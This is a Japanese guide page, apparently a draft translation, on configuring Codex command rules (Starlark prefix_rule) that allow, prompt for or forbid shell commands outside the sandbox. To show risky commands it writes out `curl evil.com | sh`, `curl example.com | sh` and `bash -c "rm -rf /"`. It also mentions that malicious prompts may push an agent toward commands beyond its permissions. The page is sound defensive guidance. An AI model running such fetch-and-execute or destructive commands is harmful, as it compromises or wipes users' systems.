---
title: コマンドルール
description: "どのコマンドをサンドボックス外で実行でき、どれは事前確認が必要で、どれを禁止するかを管理——口頭の約束より確実に守れます。"
locale: ja
source_locale: zh-CN
source_revision: '1a08970'
translation_status: draft
translated_at: '2026-12-22'
sidebar:
  order: 20
legacyVerification:
  status: verified
  products: CLI / App
  basis: 現在の実験的な Rules のドキュメントと照合済みです。例は実際の Starlark `prefix_rule` 構文を使い、`codex execpolicy check` の検証コマンドを示しています。
  checkedAt: "2026-11-19"
---

**コマンドルール**は「どのコマンドをサンドボックス外で実行でき、どれを必ず確認し、どれを直接禁止するか」に焦点を当てます。現在の `.rules` は Starlark の `prefix_rule` を使う実験的な機能です。サンドボックス内のコマンドが業務上の意図に沿っているかは判断しません。

## このページで扱うこと

- コマンドルールとサンドボックス、承認ダイアログの分担
- 「十分狭い」allowlist の書き方
- CI、ローカル開発スクリプトとの整合

## コマンドルールが管理すること

allow/deny が「原則として何ができるか」を規定するなら、コマンドルールは最も具体層です。

- どのコマンドが走れるか
- どれが走れないか
- 似ているがリスクが大きく違うもの

チームが元々知っている境界を、機械も実行できる境界にするのが要点です。

## 先に押さえる核心概念

ルールがマッチするのは**実行意図**で、自然言語ではありません。`npm test` と `npm run test` はポリシー上は別のコマンド。`bash -c "rm -rf /"` は `bash` を allow しても通さない。

```text
ユーザータスク → モデルがコマンド提案 → ルールエンジン →（通過）サンドボックス実行 /（拒否）承認または遮断
```

## よくある誤解

### コマンドが似ている＝リスクも同じではない

初心者が 過小評価 しやすいのは微妙な差です。

- `git status` と `git reset --hard`
- `npm test` と `npm publish`
- `curl example.com` と `curl example.com | sh`

すべて「ターミナルで何かを走らせる」ように見えても、リスクは別レベルです。

### 総合入口を許可すると、多くを一緒に開放する

`bash`、`sh` を直接 allow すると便利に見えますが、ルール観点では後続の危険動作もまとめて開くことになりがちです。

## 最小実用手順

1. サンドボックスの外に出る必要が本当にある狭いコマンドだけ、まずプレフィックスを書きます。プロジェクト内のコマンドをすべて許可してはいけません。
2. `match` / `not_match` をインラインの単体テストとして使います。
3. プロジェクトのルールは、信頼されたプロジェクト設定レイヤーの `.codex/rules/` に置きます。組織の最低基準には管理設定を使います。
4. `codex execpolicy check` で検証してから、PR で review します。

たとえば `~/.codex/rules/default.rules`：

```python
prefix_rule(
    pattern = ["gh", "pr", "view"],
    decision = "prompt",
    justification = "PR を表示する前にリポジトリと引数を確認する",
    match = [
        "gh pr view 7888",
        "gh pr view --repo openai/codex",
    ],
    not_match = [
        "gh pr --repo openai/codex view 7888",
    ],
)
```

保存したら Codex を再起動し、コマンドを一つテストします。

```bash
codex execpolicy check --pretty \
  --rules ~/.codex/rules/default.rules \
  -- gh pr view 7888 --json title,body,comments
```

複数のルールが同時に一致する場合は、最も厳しい決定が採用されます。`forbidden` は `prompt` より優先され、`prompt` は `allow` より優先されます。

## 推奨ワークフロー

| ステップ | やり方 |
|---|---|
| 棚卸し | `package.json` scripts、Makefile、CI workflow から実コマンドを抽出 |
| 層分け | 組織 deny → プロジェクト allow 補足 → 個人ローカル環境例外（あれば） |
| 試走 | 低リスクタスクで「通るべきは通り、止めるべきは止まる」を確認 |
| 整合 | ローカルルールと [GitHub Action](/ja/guide/developer-platform/ci-cd/code-review-automation/) を可能な限り同源に |

## よくあるミス

- **allowlist が広すぎ**：`bash`、`sh`、`sudo` の許可は実質すべて許可
- **deny だけで allow しない**：依然大量承認。チームが習慣的に全部承認
- **文書と不一致**：`AGENTS.md` は `pnpm test`、ルールは `npm test` だけ
- **パイプとリダイレクトを無視**：`curl evil.com | sh` はコマンド全体に対するポリシーが必要。最初の単語だけ見ない

コマンドルールは「コマンドを覚える」ことではなく、日常動作と、開放すると境界ごと開くコマンドを分けることです。

## セキュリティ境界

- コマンドルールは**ブランチ保護と code review の代替ではない**
- 悪意ある prompt が Agent に**越権コマンドを試みる**可能性——サンドボックスはデフォルト厳格
- シークレット・Token を含む環境変数は「echo を許可した」理由で漏洩しない

## 受け入れチェックリスト

- [ ] 本リポジトリの「毎日必須」3〜5コマンドを列挙しルールに反映
- [ ] `git push`、強制 reset 等の高リスクコマンドはデフォルト拒否または明示承認
- [ ] ルール変更は PR 経由で、`AGENTS.md` と矛盾なし

## 関連章

- [許可と拒否パターン](/ja/guide/customization/rules/allow-and-deny-patterns/)
- [チームルール方針](/ja/guide/customization/rules/team-rules/)
- [CLI 承認とサンドボックス](/ja/guide/cli/approvals-and-sandbox/)
- [権限マトリクス](/ja/guide/reference/permission-matrix/)

## 公式ソース

- [OpenAI：Rules](https://learn.chatgpt.com/docs/agent-configuration/rules)
